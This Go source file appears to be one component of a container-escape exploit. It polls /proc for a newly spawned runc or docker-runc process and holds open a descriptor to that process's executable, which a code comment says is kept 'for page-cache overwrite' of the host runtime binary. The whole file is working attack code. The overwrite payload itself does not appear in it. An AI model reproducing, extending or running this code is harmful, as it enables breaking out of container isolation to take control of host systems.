package targets

import (
	"context"
	"fmt"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"
)

// CapturedTarget is a newly spawned runtime (runc) process whose executable
// remains open for page-cache overwrite.
type CapturedTarget struct {
	PID     int
	FD      int
	ExePath string
	File    *os.File
}

func IsTargetProcess(pid int) (bool, string) {
	exePath := fmt.Sprintf("/proc/%d/exe", pid)
	exe, _ := os.Readlink(exePath)
	base := filepath.Base(exe)
	if base == "runc" || base == "docker-runc" {
		return true, exePath
	}

	cmdline, _ := os.ReadFile(fmt.Sprintf("/proc/%d/cmdline", pid))
	cmd := string(cmdline)
	if strings.Contains(cmd, "runc") && strings.Contains(cmd, "init") {
		return true, exePath
	}
	if cmd == "/proc/self/exe\x00init\x00" {
		return true, exePath
	}
	argv0 := strings.SplitN(cmd, "\x00", 2)[0]
	if base := filepath.Base(argv0); base == "runc" || base == "docker-runc" {
		return true, exePath
	}
	return false, ""
}

// CaptureTarget watches /proc for a newly spawned runc process and keeps its
// executable fd open. A zero timeout waits until ctx is canceled.
func CaptureTarget(ctx context.Context, timeout time.Duration) (*CapturedTarget, error) {
	var deadline time.Time
	if timeout > 0 {
		deadline = time.Now().Add(timeout)
	}

	maxPID := 0
	if entries, err := os.ReadDir("/proc"); err == nil {
		for _, e := range entries {
			if pid, err := strconv.Atoi(e.Name()); err == nil && pid > maxPID {
				maxPID = pid
			}
		}
	}

	for {
		if err := ctx.Err(); err != nil {
			return nil, err
		}
		if !deadline.IsZero() && time.Now().After(deadline) {
			return nil, fmt.Errorf("no runtime process appeared within %s", timeout)
		}
		entries, err := os.ReadDir("/proc")
		if err != nil {
			return nil, err
		}
		for _, e := range entries {
			pid, err := strconv.Atoi(e.Name())
			if err != nil || pid <= maxPID {
				continue
			}
			maxPID = pid
			ok, exePath := IsTargetProcess(pid)
			if !ok {
				continue
			}
			for retry := 0; retry < 50; retry++ {
				f, err := os.Open(exePath)
				if err == nil {
					return &CapturedTarget{
						PID:     pid,
						FD:      int(f.Fd()),
						ExePath: exePath,
						File:    f,
					}, nil
				}
				time.Sleep(time.Millisecond)
			}
		}
		select {
		case <-ctx.Done():
			return nil, ctx.Err()
		case <-time.After(2 * time.Millisecond):
		}
	}
}
